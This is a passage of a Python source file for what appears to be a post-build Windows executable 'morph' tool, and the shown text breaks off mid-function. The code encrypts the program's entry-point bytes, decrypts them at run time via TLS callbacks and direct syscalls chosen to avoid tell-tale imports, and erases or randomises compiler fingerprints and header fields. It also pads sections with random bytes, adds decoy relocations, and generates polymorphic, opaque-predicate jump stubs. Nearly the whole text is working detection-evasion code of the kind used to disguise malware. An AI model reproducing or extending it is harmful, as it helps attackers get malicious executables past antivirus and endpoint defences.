#!/usr/bin/env python3
"""Post-build PE morph: OEP cookie + reloc spice, section/layout noise.

OEP bytes are XOR'd in-place. C++ TLS unlocks them via NtProtectVirtualMemory
syscalls — no VirtualProtect IAT, no planted RX stub, no ImageBase VAs.
Uses stock pefile only. Never calls pe.write() — it can reshuffle headers.
"""

from __future__ import annotations

import argparse
import hashlib
import os
import random
import struct
import sys

try:
    import pefile
except ImportError:
    print("pefile missing — apt install python3-pefile", file=sys.stderr)
    sys.exit(2)

IMAGE_SIZEOF_SECTION_HEADER = 40
IMAGE_DIRECTORY_ENTRY_IMPORT = 1
IMAGE_DIRECTORY_ENTRY_EXCEPTION = 3
IMAGE_DIRECTORY_ENTRY_BASERELOC = 5
IMAGE_DIRECTORY_ENTRY_TLS = 9
IMAGE_REL_BASED_ABSOLUTE = 0
IMAGE_REL_BASED_DIR64 = 10
TLS_DIR64_SIZE = 40
SCN_CODE_RX = 0x60000020
SCN_DATA_R = 0x40000040
SCN_DATA_RW = 0xC0000040
SCN_MEM_WRITE = 0x80000000
OEP_COOKIE_SIZE = 64
SCN_MEM_DISCARDABLE = 0x02000000
KEEP_SECTION_NAMES = {b".reloc", b".pdata", b".xdata", b".rsrc", b".tls"}
_MORPH_LEVEL = 2
_NO_SECTIONS = False


def _rng(seed: str) -> random.Random:
    h = hashlib.sha256(seed.encode("utf-8")).digest()
    return random.Random(int.from_bytes(h[:8], "little"))


def _rng_tag(seed: str, tag: str) -> random.Random:
    h = hashlib.sha256((seed + ":" + tag).encode("utf-8")).digest()
    return random.Random(int.from_bytes(h[:8], "little"))


def _align(n: int, a: int) -> int:
    if a <= 1:
        return n
    return (n + a - 1) // a * a


def _rand_name(rng: random.Random, n: int = 5) -> str:
    abc = "abcdefghijklmnopqrstuvwxyz"
    return "." + "".join(rng.choice(abc) for _ in range(n))


def _u32(n: int) -> bytes:
    return struct.pack("<I", n & 0xFFFFFFFF)


def _e_lfanew(blob: bytearray | bytes) -> int:
    return struct.unpack_from("<I", blob, 0x3C)[0]


def _opt_off(pe: pefile.PE) -> int:
    return int(pe.DOS_HEADER.e_lfanew) + 24


def _is_pe32plus(pe: pefile.PE) -> bool:
    return pe.FILE_HEADER.SizeOfOptionalHeader >= 240


def _dd_off(pe: pefile.PE, index: int) -> int:
    base = _opt_off(pe) + (112 if _is_pe32plus(pe) else 96)
    return base + index * 8


def _section_table_off(pe: pefile.PE) -> int:
    return int(pe.DOS_HEADER.e_lfanew) + 24 + int(pe.FILE_HEADER.SizeOfOptionalHeader)


def _parse(blob: bytearray | bytes) -> pefile.PE:
    return pefile.PE(data=bytes(blob))


def _section_table_room(pe: pefile.PE, blob: bytearray) -> int:
    if not pe.sections:
        return 0
    e_lfanew = int(pe.DOS_HEADER.e_lfanew)
    nsec = struct.unpack_from("<H", blob, e_lfanew + 6)[0]
    sec_off = _section_table_off(pe)
    used = sec_off + nsec * IMAGE_SIZEOF_SECTION_HEADER
    size_of_headers = int(pe.OPTIONAL_HEADER.SizeOfHeaders)
    raws = [int(s.PointerToRawData) for s in pe.sections if int(s.PointerToRawData) > 0]
    first_raw = min(raws) if raws else size_of_headers
    limit = min(first_raw, size_of_headers, len(blob))
    if limit <= used:
        return 0
    return (limit - used) // IMAGE_SIZEOF_SECTION_HEADER


def _image_end_rva(pe: pefile.PE) -> int:
    # Virtual layout ignores SizeOfRawData. Using raw size after .reloc slack
    # growth left a VA hole; Win11 then returns ERROR_BAD_EXE_FORMAT (193).
    align = int(pe.OPTIONAL_HEADER.SectionAlignment) or 0x1000
    end = int(pe.OPTIONAL_HEADER.SizeOfImage) or 0
    for sec in pe.sections:
        va = int(sec.VirtualAddress)
        vs = max(int(sec.Misc_VirtualSize), 1)
        end = max(end, va + _align(vs, align))
    return end


def _file_end_raw(pe: pefile.PE, blob: bytearray) -> int:
    end = len(blob)
    for sec in pe.sections:
        raw = int(sec.PointerToRawData)
        rsz = int(sec.SizeOfRawData)
        if raw > 0 and rsz > 0:
            end = max(end, raw + rsz)
    return end


def _append_section(blob: bytearray, pe: pefile.PE, name: str, data: bytes, characteristics: int) -> bool:
    if not data or not pe.sections:
        return False
    if _section_table_room(pe, blob) < 1:
        return False

    e_lfanew = int(pe.DOS_HEADER.e_lfanew)
    nsec = struct.unpack_from("<H", blob, e_lfanew + 6)[0]
    opt_off = _opt_off(pe)
    sec_off = _section_table_off(pe)
    hdr_off = sec_off + nsec * IMAGE_SIZEOF_SECTION_HEADER

    file_align = pe.OPTIONAL_HEADER.FileAlignment or 0x200
    sect_align = pe.OPTIONAL_HEADER.SectionAlignment or 0x1000
    size_of_headers = int(pe.OPTIONAL_HEADER.SizeOfHeaders)
    if hdr_off < 0x40 or hdr_off + IMAGE_SIZEOF_SECTION_HEADER > min(size_of_headers, len(blob)):
        return False

    virt_size = len(data)
    raw_size = _align(len(data), file_align)
    if raw_size <= 0:
        return False
    virt_addr = _align(_image_end_rva(pe), sect_align)
    raw_ptr = _align(_file_end_raw(pe, blob), file_align)
    if raw_ptr < size_of_headers or virt_addr < sect_align:
        return False

    if len(blob) < raw_ptr:
        blob.extend(b"\x00" * (raw_ptr - len(blob)))

    name_b = name.encode("ascii", "replace")[:8].ljust(8, b"\x00")
    hdr = name_b + struct.pack(
        "<IIIIIIHHI",
        virt_size,
        virt_addr,
        raw_size,
        raw_ptr,
        0,
        0,
        0,
        0,
        characteristics & 0xFFFFFFFF,
    )
    blob[hdr_off : hdr_off + IMAGE_SIZEOF_SECTION_HEADER] = hdr
    struct.pack_into("<H", blob, e_lfanew + 6, nsec + 1)
    struct.pack_into("<I", blob, opt_off + 56, virt_addr + _align(virt_size, sect_align))
    struct.pack_into("<I", blob, opt_off + 64, 0)

    blob.extend(data)
    if raw_size > len(data):
        blob.extend(b"\x00" * (raw_size - len(data)))
    return True


def _fill_section_slack(blob: bytearray, pe: pefile.PE, rng: random.Random) -> int:
    filled = 0
    file_align = pe.OPTIONAL_HEADER.FileAlignment or 0x200
    hdr_end = max(int(pe.OPTIONAL_HEADER.SizeOfHeaders), 0x200)
    for sec in pe.sections:
        raw_ptr = int(sec.PointerToRawData)
        raw_sz = int(sec.SizeOfRawData)
        if raw_ptr < hdr_end or raw_sz <= 0:
            continue
        virt = int(sec.Misc_VirtualSize)
        used = min(virt, raw_sz) if virt else raw_sz
        if used >= raw_sz:
            continue
        start = raw_ptr + used
        end = raw_ptr + raw_sz
        if start < hdr_end or end > len(blob) or end <= start:
            continue
        span = end - start
        blob[start:end] = bytes(rng.getrandbits(8) for _ in range(span))
        filled += span
    return filled


def _append_overlay(blob: bytearray, data: bytes) -> None:
    if data:
        blob.extend(data)


def _morph_dos_stub(blob: bytearray, rng: random.Random) -> None:
    if len(blob) < 0x40:
        return
    e_lfanew = _e_lfanew(blob)
    if e_lfanew < 0x50 or e_lfanew + 4 > len(blob):
        return
    start = 0x4E
    end = min(e_lfanew, 0x80)
    if end - start < 12:
        return
    msgs = (
        b"This program cannot be run in DOS mode.",
        b"Cannot be run in DOS mode.",
        b"This program requires Microsoft Windows.",
        b"Win32 application.",
    )
    msg = msgs[rng.randint(0, len(msgs) - 1)]
    pad = bytearray(end - start)
    pad[: min(len(msg), len(pad))] = msg[: len(pad)]
    if len(msg) < len(pad):
        pad[len(msg)] = 0x0D
    blob[start:end] = bytes(pad)


def _wipe_rich(blob: bytearray, rng: random.Random) -> None:
    if len(blob) < 0x44:
        return
    e_lfanew = _e_lfanew(blob)
    if e_lfanew < 0x40 or e_lfanew + 4 > len(blob):
        return
    if bytes(blob[e_lfanew : e_lfanew + 4]) != b"PE\x00\x00":
        return
    rich = blob.find(b"Rich", 0x40, e_lfanew)
    if rich < 0 or rich + 8 > e_lfanew:
        return
    dans = blob.find(b"DanS", 0x40, rich)
    start = dans if dans >= 0 else max(0x40, rich - 16)
    start = max(start, 0x40)
    end = min(rich + 8, e_lfanew)
    if end <= start:
        return
    blob[start:end] = bytes(rng.getrandbits(8) for _ in range(end - start))


def _patch_hdr_noise(blob: bytearray, pe: pefile.PE, rng: random.Random) -> None:
    e = int(pe.DOS_HEADER.e_lfanew)
    opt = e + 24
    struct.pack_into("<I", blob, e + 8, rng.randint(0x5F000000, 0x65000000))
    ch = struct.unpack_from("<H", blob, e + 22)[0]
    ch |= 0x0020
    if rng.random() < 0.55:
        ch |= 0x0200
    struct.pack_into("<H", blob, e + 22, ch & 0xFFFF)
    blob[opt + 2] = rng.choice([14, 15, 16])
    blob[opt + 3] = rng.randint(0, 40)
    struct.pack_into("<H", blob, opt + 40, rng.choice([6, 10]))
    struct.pack_into("<H", blob, opt + 42, rng.choice([0, 1, 2, 3]))
    struct.pack_into("<H", blob, opt + 44, rng.choice([6, 10]))
    struct.pack_into("<H", blob, opt + 46, rng.randint(0, 40))
    struct.pack_into("<I", blob, opt + 64, 0)
    dll = struct.unpack_from("<H", blob, opt + 70)[0]
    dll |= 0x0160
    if rng.random() < 0.75:
        dll |= 0x8000
    if rng.random() < 0.4:
        dll |= 0x0200
    struct.pack_into("<H", blob, opt + 70, dll & 0xFFFF)
    stack_res = rng.choice((0x100000, 0x140000, 0x180000, 0x200000, 0x280000, 0x300000, 0x400000))
    stack_cmt = rng.choice((0x1000, 0x2000, 0x4000))
    heap_res = rng.choice((0x100000, 0x140000, 0x180000, 0x200000))
    heap_cmt = rng.choice((0x1000, 0x2000))
    if _is_pe32plus(pe):
        struct.pack_into("<Q", blob, opt + 72, stack_res)
        struct.pack_into("<Q", blob, opt + 80, stack_cmt)
        struct.pack_into("<Q", blob, opt + 88, heap_res)
        struct.pack_into("<Q", blob, opt + 96, heap_cmt)
    else:
        struct.pack_into("<I", blob, opt + 72, stack_res)
        struct.pack_into("<I", blob, opt + 76, stack_cmt)
        struct.pack_into("<I", blob, opt + 80, heap_res)
        struct.pack_into("<I", blob, opt + 84, heap_cmt)
    dos_end = min(e, 0x3C)
    for i in range(0x1C, dos_end):
        blob[i] = rng.randint(0, 255)


def _rva_to_off(pe: pefile.PE, rva: int) -> int | None:
    for sec in pe.sections:
        va = int(sec.VirtualAddress)
        vs = max(int(sec.Misc_VirtualSize), int(sec.SizeOfRawData))
        raw = int(sec.PointerToRawData)
        if raw > 0 and va <= rva < va + vs:
            return raw + (rva - va)
    return None


def _va_to_off(pe: pefile.PE, va: int) -> int | None:
    return _rva_to_off(pe, va - int(pe.OPTIONAL_HEADER.ImageBase))


def _disp32(next_rva: int, dest_rva: int) -> bytes:
    return struct.pack("<I", (dest_rva - next_rva) & 0xFFFFFFFF)


def _grow_virtual_size(blob: bytearray, sec: pefile.SectionStructure, new_vs: int) -> bool:
    raw_sz = int(sec.SizeOfRawData)
    if new_vs <= 0 or new_vs > raw_sz:
        return False
    cur = int(sec.Misc_VirtualSize)
    if new_vs <= cur:
        return True
    off = sec.get_file_offset() + 8
    if off < 0x80 or off + 4 > len(blob):
        return False
    struct.pack_into("<I", blob, off, new_vs)
    return True


def _find_cave(
    pe: pefile.PE, min_size: int, *, executable: bool = False, writable: bool = False
) -> dict | None:
    skip = {b".reloc", b".pdata", b".xdata", b".rsrc", b".idata"}
    best = None
    for sec in pe.sections:
        raw_name = bytes(sec.Name).split(b"\x00", 1)[0]
        if raw_name in skip:
            continue
        chars = int(sec.Characteristics)
        if executable and (chars & 0x20000000) == 0:
            continue
        if writable and (chars & 0x80000000) == 0:
            continue
        raw = int(sec.PointerToRawData)
        rsz = int(sec.SizeOfRawData)
        vs = int(sec.Misc_VirtualSize)
        if raw <= 0 or rsz <= 0 or vs <= 0 or rsz <= vs:
            continue
        slack = rsz - vs
        if slack < min_size + 16:
            continue
        aligned = _align(int(sec.VirtualAddress) + vs, 16)
        waste = aligned - (int(sec.VirtualAddress) + vs)
        if slack - waste < min_size:
            continue
        cand = {
            "sec": sec,
            "rva": aligned,
            "off": raw + (aligned - int(sec.VirtualAddress)),
            "size": slack - waste,
        }
        if best is None or cand["size"] < best["size"]:
            best = cand
    return best


def _tls_info(blob: bytearray, pe: pefile.PE) -> dict | None:
    if pe.FILE_HEADER.Machine != 0x8664:
        return None
    rva = int(pe.OPTIONAL_HEADER.DATA_DIRECTORY[IMAGE_DIRECTORY_ENTRY_TLS].VirtualAddress)
    if rva <= 0:
        return None
    off = _rva_to_off(pe, rva)
    if off is None or off + TLS_DIR64_SIZE > len(blob):
        return None
    _start, _end, _idx, cbs_va, _zf, _ch = struct.unpack_from("<QQQQII", blob, off)
    if cbs_va == 0:
        return None
    cb_off = _va_to_off(pe, cbs_va)
    if cb_off is None or cb_off + 8 > len(blob):
        return None
    first = struct.unpack_from("<Q", blob, cb_off)[0]
    if first == 0:
        return None
    ib = int(pe.OPTIONAL_HEADER.ImageBase)
    return {
        "dir_off": off,
        "cb_off": cb_off,
        "first_va": first,
        "first_rva": first - ib,
        "image_base": ib,
    }


def _poly_eax_op(rng: random.Random) -> bytes:
    kind = rng.randint(0, 9)
    imm = rng.randint(1, 0x7FFFFFFF)
    rot = rng.randint(1, 31)
    if kind == 0:
        return b"\xB8" + _u32(imm)
    if kind == 1:
        return b"\x05" + _u32(imm)
    if kind == 2:
        return b"\x35" + _u32(imm)
    if kind == 3:
        return b"\x2D" + _u32(imm)
    if kind == 4:
        return b"\xC1\xC0" + bytes([rot])
    if kind == 5:
        return b"\xC1\xC8" + bytes([rot])
    if kind == 6:
        return b"\xF7\xD0"
    if kind == 7:
        return b"\x0F\xC8"
    if kind == 8:
        return b"\x90" * rng.randint(1, 3)
    return b"\xF3\x90"


def _poly_opaque_true(rng: random.Random) -> bytes:
    dead = bytes(rng.getrandbits(8) for _ in range(rng.randint(2, 8)))
    return b"\x83\xC8\x01\x75" + bytes([len(dead)]) + dead


def _poly_opaque_false(rng: random.Random) -> bytes:
    dead = bytes(rng.getrandbits(8) for _ in range(rng.randint(2, 8)))
    return b"\x31\xC0\x74" + bytes([len(dead)]) + dead


def _poly_push_volatile() -> bytes:
    return (
        b"\x9C"
        b"\x50\x53\x51\x52\x56\x57\x55"
        b"\x41\x50\x41\x51\x41\x52\x41\x53"
    )


def _poly_pop_volatile() -> bytes:
    return (
        b"\x41\x5B\x41\x5A\x41\x59\x41\x58"
        b"\x5D\x5F\x5E\x5A\x59\x5B\x58"
        b"\x9D"
    )


def _poly_stack_guard(rng: random.Random) -> tuple[bytes, bytes]:
    """Balanced prologue/epilogue so EP stack matches the loader's."""
    kind = rng.randint(0, 2)
    if kind == 0:
        return b"\x53", b"\x5B"  # push rbx / pop rbx
    if kind == 1:
        return b"\x51\x52", b"\x5A\x59"  # push rcx,rdx
    return b"\x48\x83\xEC\x20", b"\x48\x83\xC4\x20"  # sub/add rsp,20h


def _encode_u32_into_r8(rng: random.Random, value: int) -> bytes:
    """Materialize `value` in r8d via xor/add — not a plaintext mov of OEP."""
    key = rng.randint(0x110011, 0x7FFFFF00)
    enc = (value ^ key) & 0xFFFFFFFF
    parts = [b"\x41\xB8" + _u32(enc)]  # mov r8d, enc
    mix = rng.randint(0, 3)
    if mix == 0:
        parts.append(b"\x41\x81\xF0" + _u32(key))  # xor r8d, key
    elif mix == 1:
        parts.append(b"\x41\x81\xC0\x00\x00\x00\x00")  # add r8d, 0
        parts.append(b"\x41\x81\xF0" + _u32(key))
    elif mix == 2:
        rot = 1 + (key & 7)
        parts.append(b"\x41\xC1\xC0" + bytes([rot]))
        parts.append(b"\x41\xC1\xC8" + bytes([rot]))
        parts.append(b"\x41\x81\xF0" + _u32(key))
    else:
        parts.append(b"\x49\x83\xF0\x00")  # xor r8, 0
        parts.append(b"\x41\x81\xF0" + _u32(key))
    return b"".join(parts)


def _build_ep_tramp(rng: random.Random, ep_rva: int, slot_rva: int) -> bytes:
    """Transfer through [slot] — slot is written by TLS. No E9 to real OEP."""
    parts: list[bytes] = []
    if rng.random() < 0.5:
        parts.append(b"\xF3\x0F\x1E\xFA")
    pro, epi = _poly_stack_guard(rng)
    parts.append(pro)
    for _ in range(rng.randint(1, 3)):
        parts.append(_poly_eax_op(rng) if rng.random() < 0.6 else _poly_opaque_false(rng))
    parts.append(epi)
    body = b"".join(parts)
    kind = rng.randint(0, 2)
    if kind == 0:
        # jmp qword [rip+disp]
        disp = _disp32(ep_rva + len(body) + 6, slot_rva)
        return body + b"\xFF\x25" + disp
    if kind == 1:
        # mov rax, [rip+disp]; jmp rax
        disp = _disp32(ep_rva + len(body) + 7, slot_rva)
        return body + b"\x48\x8B\x05" + disp + b"\xFF\xE0"
    # push qword [rip+disp]; ret
    disp = _disp32(ep_rva + len(body) + 6, slot_rva)
    return body + b"\xFF\x35" + disp + b"\xC3"


def _oep_magic(seed: str) -> int:
    h = hashlib.sha256((seed + ":oepmag").encode("utf-8")).digest()
    m = int.from_bytes(h[:4], "little")
    return m if m else 0x51A3C70D


def _crypt_bytes(data: bytes, key: int, add: int, kind: int, encrypt: bool = True) -> bytes:
    out = bytearray(data)
    k = key & 0xFF
    a = add & 0xFF
    if a == 0:
        a = 1
    kind &= 3
    for i in range(len(out)):
        if kind == 2:
            if encrypt:
                out[i] = ((out[i] - a) & 0xFF) ^ k
            else:
                out[i] = ((out[i] ^ k) + a) & 0xFF
            k = (k + a) & 0xFF
        elif kind == 1:
            out[i] ^= k
            k = ((k ^ a) + 1) & 0xFF
        elif kind == 3:
            out[i] ^= k
            k = ((k + a) ^ (i & 0xFF)) & 0xFF
        else:
            out[i] ^= k
            k = (k + a) & 0xFF
    return bytes(out)


def _xor_roll(data: bytes, key: int, add: int) -> bytes:
    return _crypt_bytes(data, key, add, 0, True)


def _sec_or_chars(blob: bytearray, sec: pefile.SectionStructure, bits: int) -> None:
    off = sec.get_file_offset() + 36
    if off < 0x80 or off + 4 > len(blob):
        return
    cur = struct.unpack_from("<I", blob, off)[0]
    struct.pack_into("<I", blob, off, cur | bits)


def _text_section(pe: pefile.PE):
    for sec in pe.sections:
        if int(sec.Characteristics) & 0x20000000 and int(sec.PointerToRawData) > 0:
            return sec
    return None


def _reloc_rvas(blob: bytearray, pe: pefile.PE) -> set[int]:
    out: set[int] = set()
    dd_off = _dd_off(pe, IMAGE_DIRECTORY_ENTRY_BASERELOC)
    if dd_off + 8 > len(blob):
        return out
    rva = struct.unpack_from("<I", blob, dd_off)[0]
    size = struct.unpack_from("<I", blob, dd_off + 4)[0]
    off = _rva_to_off(pe, rva) if rva else None
    if off is None or size < 8:
        return out
    end = min(off + size, len(blob))
    p = off
    while p + 8 <= end:
        page, bsz = struct.unpack_from("<II", blob, p)
        if bsz < 8 or p + bsz > end:
            break
        for i in range(8, bsz, 2):
            w = struct.unpack_from("<H", blob, p + i)[0]
            if (w >> 12) == 0:
                continue
            out.add(page + (w & 0xFFF))
        p += bsz
    return out


def _reloc_append_block(blob: bytearray, pe: pefile.PE, page_rva: int, entries: list[int]) -> bool:
    """Append a reloc block into .reloc raw slack. Type-0 is ignored by the loader."""
    if not entries or not _is_pe32plus(pe):
        return False
    dd_off = _dd_off(pe, IMAGE_DIRECTORY_ENTRY_BASERELOC)
    if dd_off + 8 > len(blob):
        return False
    dir_rva = struct.unpack_from("<I", blob, dd_off)[0]
    dir_sz = struct.unpack_from("<I", blob, dd_off + 4)[0]
    if dir_rva == 0 or dir_sz < 8:
        return False
    dir_file = _rva_to_off(pe, dir_rva)
    if dir_file is None:
        return False
    reloc_sec = None
    for sec in pe.sections:
        va = int(sec.VirtualAddress)
        vs = max(int(sec.Misc_VirtualSize), int(sec.SizeOfRawData))
        if va <= dir_rva < va + vs:
            reloc_sec = sec
            break
    if reloc_sec is None:
        return False
    words = list(entries)
    if len(words) % 2 == 1:
        words.append(0)
    block_size = 8 + 2 * len(words)
    raw0 = int(reloc_sec.PointerToRawData)
    raw_sz = int(reloc_sec.SizeOfRawData)
    used_end = dir_file + dir_sz
    if used_end + block_size > raw0 + raw_sz or used_end + block_size > len(blob):
        return False
    page_rva &= ~0xFFF
    struct.pack_into("<II", blob, used_end, page_rva, block_size)
    off = used_end + 8
    for w in words:
        struct.pack_into("<H", blob, off, w & 0xFFFF)
        off += 2
    struct.pack_into("<I", blob, dd_off + 4, dir_sz + block_size)
    new_vs = (dir_rva - int(reloc_sec.VirtualAddress)) + dir_sz + block_size
    _grow_virtual_size(blob, reloc_sec, new_vs)
    return True


def _grow_reloc_slack(blob: bytearray, pe: pefile.PE, extra: int) -> int:
    """Extend .reloc raw if it is the last mapped section so spice can vary size."""
    if extra <= 0 or not pe.sections:
        return 0
    reloc_sec = None
    for sec in pe.sections:
        if bytes(sec.Name).split(b"\x00", 1)[0] == b".reloc":
            reloc_sec = sec
            break
    if reloc_sec is None:
        return 0
    file_align = pe.OPTIONAL_HEADER.FileAlignment or 0x200
    extra = _align(extra, file_align)
    raw = int(reloc_sec.PointerToRawData)
    rsz = int(reloc_sec.SizeOfRawData)
    insert = raw + rsz
    if raw <= 0 or insert > len(blob):
        return 0
    blob[insert:insert] = b"\x00" * extra
    hdr = reloc_sec.get_file_offset()
    struct.pack_into("<I", blob, hdr + 16, rsz + extra)
    for sec in pe.sections:
        pr = int(sec.PointerToRawData)
        if pr >= insert:
            struct.pack_into("<I", blob, sec.get_file_offset() + 20, pr + extra)
    return extra


def _spice_relocs(blob: bytearray, pe: pefile.PE, rng: random.Random, extra_rvas: list[int]) -> int:
    n = 0
    by_page: dict[int, list[int]] = {}
    for rva in extra_rvas:
        if rva <= 0:
            continue
        page = rva & ~0xFFF
        by_page.setdefault(page, []).append((IMAGE_REL_BASED_DIR64 << 12) | (rva & 0xFFF))
    for page, ents in by_page.items():
        if _reloc_append_block(blob, pe, page, ents):
            n += len(ents)
    pages = [
        int(pe.OPTIONAL_HEADER.BaseOfCode) & ~0xFFF,
        extra_rvas[0] & ~0xFFF if extra_rvas else 0x1000,
    ]
    for _ in range(rng.randint(2, 6)):
        dummy_n = rng.randint(8, 40)
        dummy_page = rng.choice(pages + [rng.randrange(0x1000, 0x30000, 0x1000)])
        dummies = [(IMAGE_REL_BASED_ABSOLUTE << 12) | rng.randint(0, 0xFFE) for _ in range(dummy_n)]
        if _reloc_append_block(blob, pe, dummy_page, dummies):
            n += dummy_n
    opt = _opt_off(pe)
    dll = struct.unpack_from("<H", blob, opt + 70)[0]
    struct.pack_into("<H", blob, opt + 70, (dll | 0x0060) & 0xFFFF)
    return n


def _cookie_chars(rng: random.Random) -> int:
    # Object-file ALIGN_* / NOT_PAGED / PRELOAD make some Win11 loaders return 193.
    return SCN_DATA_RW


def _decoy_chars(rng: random.Random) -> int:
    chars = SCN_DATA_R
    if rng.random() < 0.45:
        chars |= SCN_MEM_DISCARDABLE
    return chars


def _pack_oep_cookie(
    pe: pefile.PE,
    oep_rva: int,
    enc_len: int,
    xor_key: int,
    xor_add: int,
    mix: int,
    magic: int,
    flags: int,
) -> bytes:
    preferred = int(pe.OPTIONAL_HEADER.ImageBase)
    reloc_rva = 0
    reloc_sz = 0
    dd = pe.OPTIONAL_HEADER.DATA_DIRECTORY
    if len(dd) > IMAGE_DIRECTORY_ENTRY_BASERELOC:
        reloc_rva = int(dd[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress)
        reloc_sz = int(dd[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size)
    text = _text_section(pe)
    text_rva = int(text.VirtualAddress) if text is not None else 0
    raw = struct.pack(
        "<IIIBBHQQIIIIIIQ",
        magic & 0xFFFFFFFF,
        oep_rva & 0xFFFFFFFF,
        enc_len & 0xFFFFFFFF,
        xor_key & 0xFF,
        xor_add & 0xFF,
        flags & 0xFFFF,
        preferred & 0xFFFFFFFFFFFFFFFF,
        preferred & 0xFFFFFFFFFFFFFFFF,
        reloc_rva & 0xFFFFFFFF,
        reloc_sz & 0xFFFFFFFF,
        0,
        text_rva & 0xFFFFFFFF,
        mix & 0xFFFFFFFF,
        mix ^ 0xA5A5A5A5,
        (preferred ^ mix) & 0xFFFFFFFFFFFFFFFF,
    )
    if len(raw) < OEP_COOKIE_SIZE:
        raw += b"\x00" * (OEP_COOKIE_SIZE - len(raw))
    return raw[:OEP_COOKIE_SIZE]


def _oep_func_room(blob: bytearray, pe: pefile.PE, oep_rva: int) -> int:
    """Bytes from OEP to the end of its .pdata runtime function."""
    dd_off = _dd_off(pe, IMAGE_DIRECTORY_ENTRY_EXCEPTION)
    if dd_off + 8 > len(blob):
        return 64
    rva, size = struct.unpack_from("<II", blob, dd_off)
    off = _rva_to_off(pe, rva) if rva else None
    if off is None or size < 12:
        return 64
    end = min(off + size, len(blob))
    p = off
    while p + 12 <= end:
        begin, stop, _unw = struct.unpack_from("<III", blob, p)
        if begin <= oep_rva < stop:
            room = stop - oep_rva
            if room > 20:
                room -= 4
            return max(16, room)
        p += 12
    return 64


def _fit_enc_len(oep_rva: int, want: int, relocs: set[int]) -> int:
    """Shrink XOR window so loader relocs are not applied to ciphertext."""
    want = max(16, min(want, 160))
    for n in range(want, 15, -1):
        if not any(oep_rva <= r < oep_rva + n for r in relocs):
            return n
    return 0


def _encrypt_oep(
    blob: bytearray, pe: pefile.PE, oep_rva: int, enc_len: int, key: int, add: int, kind: int = 0
) -> bool:
    off = _rva_to_off(pe, oep_rva)
    if off is None or enc_len < 16 or off + enc_len > len(blob):
        return False
    text = _text_section(pe)
    if text is None:
        return False
    raw0 = int(text.PointerToRawData)
    raw1 = raw0 + int(text.SizeOfRawData)
    if off < raw0 or off + enc_len > raw1:
        return False
    blob[off : off + enc_len] = _crypt_bytes(bytes(blob[off : off + enc_len]), key, add, kind, True)
    return True


def _build_computed_oep(rng: random.Random, stub_rva: int, oep_rva: int) -> bytes:
    """Fallback if TLS cannot be hooked: reconstruct ImageBase via RIP, then jmp rax."""
    parts: list[bytes] = []
    if rng.random() < 0.5:
        parts.append(b"\xF3\x0F\x1E\xFA")
    pro, epi = _poly_stack_guard(rng)
    parts.append(pro)
    for _ in range(rng.randint(1, 2)):
        parts.append(_poly_opaque_false(rng))
    parts.append(epi)
    # lea rax, [rip] ; add rax, (oep - next)
    prefix = b"".join(parts)
    lea = b"\x48\x8D\x05\x00\x00\x00\x00"
    add_r8 = _encode_u32_into_r8(rng, 0)  # patched after we know lea_next
    # We'll emit: lea rax,[rip+0]; then encode (oep_rva-lea_next) into r8; add rax,r8; jmp rax
    lea_off = len(prefix)
    lea_next = stub_rva + lea_off + 7
    delta = (oep_rva - lea_next) & 0xFFFFFFFF
    body = prefix + lea + _encode_u32_into_r8(rng, delta) + b"\x4C\x01\xC0\xFF\xE0"
    return body


def _plant_bytes(blob: bytearray, off: int, data: bytes) -> None:
    blob[off : off + len(data)] = data


def _cookie_pad(rng: random.Random, magic: int, n: int) -> bytes:
    pad = bytearray(rng.getrandbits(8) for _ in range(n))
    for i in range(0, len(pad) - 3, 8):
        if struct.unpack_from("<I", pad, i)[0] == magic:
            struct.pack_into("<I", pad, i, magic ^ 0xA5A5A5A5)
    return bytes(pad)


def _finish_cookie(
    blob: bytearray,
    pe: pefile.PE,
    rng: random.Random,
    oep: int,
    enc_len: int,
    xor_key: int,
    xor_add: int,
    kind: int,
    cookie_rva: int,
    cookie_off: int,
) -> bool:
    if cookie_off < 0x40 or cookie_off + OEP_COOKIE_SIZE > len(blob):
        return False
    if not _encrypt_oep(blob, pe, oep, enc_len, xor_key, xor_add, kind):
        blob[cookie_off : cookie_off + 4] = b"\x00\x00\x00\x00"
        return False
    _spice_relocs(blob, pe, rng, [cookie_rva + 24])
    return True


def _install_oep_tls(
    blob: bytearray, pe: pefile.PE, rng: random.Random, want_tls: bool, seed: str = ""
) -> str:
    """XOR OEP in-place and plant an RVA cookie. C++ TLS unlocks via syscalls."""
    if pe.FILE_HEADER.Machine != 0x8664:
        return "skip"
    oep = int(pe.OPTIONAL_HEADER.AddressOfEntryPoint)
    if oep <= 0:
        return "skip"

    tls = _tls_info(blob, pe)
    text = _text_section(pe)
    room = _oep_func_room(blob, pe, oep)
    enc_len = _fit_enc_len(oep, min(room, 32 + rng.randint(0, 128)), _reloc_rvas(blob, pe))
    xor_key = rng.randint(1, 255)
    xor_add = rng.randint(1, 255)
    kind = rng.randint(0, 3)
    flags = kind | ((rng.getrandbits(8) << 8) & 0xFF00)
    magic = _oep_magic(seed)
    cave_x = _find_cave(pe, 96, executable=True)

    if tls and text is not None and enc_len >= 16:
        grow_pick = {
            1: (0x200, 0x400),
            2: (0x200, 0x400, 0x600, 0x800, 0xA00, 0xC00),
            3: (0x600, 0x800, 0xA00, 0xC00, 0x1000),
        }[_MORPH_LEVEL]
        grow = _grow_reloc_slack(blob, pe, rng.choice(grow_pick))
        if grow:
            pe = _parse(blob)
        cookie = _pack_oep_cookie(
            pe, oep, enc_len, xor_key, xor_add, rng.getrandbits(32), magic, flags
        )
        rw_cave = _find_cave(pe, OEP_COOKIE_SIZE + 16, writable=True)
        planted = False
        mode = ""
        if rw_cave and rng.random() < (0.85 if _MORPH_LEVEL <= 1 else 0.45 if _MORPH_LEVEL == 2 else 0.2):
            off = int(rw_cave["off"])
            rva = int(rw_cave["rva"])
            cave_delta = rva - int(rw_cave["sec"].VirtualAddress)
            if cave_delta < 0 or cave_delta > 0xF000:
                rw_cave = None
            elif off >= 0x200 and off + OEP_COOKIE_SIZE <= len(blob):
                _plant_bytes(blob, off, cookie)
                used = (rva - int(rw_cave["sec"].VirtualAddress)) + OEP_COOKIE_SIZE
                _grow_virtual_size(blob, rw_cave["sec"], used)
                if _finish_cookie(blob, pe, rng, oep, enc_len, xor_key, xor_add, kind, rva, off):
                    planted = True
                    mode = "tls-cave"
        if not planted and _NO_SECTIONS:
            return "skip"
        if not planted:
            prefix = rng.choice((0, 8, 16, 24, 32, 48, 64, 80, 96, 128))
            pad = _cookie_pad(rng, magic, rng.randint(80, 280))
            payload = _cookie_pad(rng, magic, prefix) + cookie + pad
